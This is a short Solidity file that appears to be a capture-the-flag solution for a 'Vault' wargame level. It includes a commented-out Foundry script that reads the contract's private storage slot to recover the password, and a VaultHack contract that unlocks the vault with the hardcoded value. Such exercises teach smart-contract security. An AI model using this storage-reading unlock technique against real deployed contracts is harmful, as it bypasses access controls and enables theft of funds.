// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

// import {Vault} from "Vault.sol";
// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";

// contract VaultScript is Script{
//     Vault public vault = Vault(0x73379d8B82Fda494ee59555f333DF7D44483fD58);
//     address private vaultAddress = address(0x73379d8B82Fda494ee59555f333DF7D44483fD58);

//     function run() external {
//         vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
//         bytes32 password = vm.load(vaultAddress,1);
//         vault.unlock(password);
//         vm.stopBroadcast();
//     }
// }

import {Vault} from "z_levels/Vault.sol";

contract VaultHack{

    address target;
    Vault vault;

    constructor(address _target){
        vault = Vault(_target);
    }

    function attack() external{

        bytes32 password = 0x412076657279207374726f6e67207365637265742070617373776f7264203a29;
        vault.unlock(password);
    }

    function getLocked() external view  returns(bool){
        return vault.locked();
    }
}